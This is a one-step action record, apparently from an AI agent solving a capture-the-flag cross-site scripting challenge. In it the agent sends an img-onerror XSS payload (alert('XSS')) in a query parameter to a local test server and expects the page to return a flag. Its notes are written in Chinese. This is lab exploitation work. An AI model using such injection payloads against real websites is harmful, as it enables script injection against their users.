# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试双引号属性值无闭合尖括号payload

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~15s, 预期PhantomJS触发alert('XSS')并返回flag或Oops响应","directly_call_identifier":"test_double_quote_attr_payload","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"url\":\"http://127.0.0.1:32798/page\",\"method\":\"GET\",\"query-params\":\"name=\u003cimg src=x onerror=\\\"alert('XSS')\\\" \",\"redirect-times\":0,\"timeout\":15,\"keyword\":\"flag\"}","human_readable_thought":"测试双引号属性值无闭合尖括号payload","identifier":"test_double_quote_attr_payload","next_movements":[{"id":"test_unclosed_double_quote_payload","op":"doing"}],"server_name":""}
```

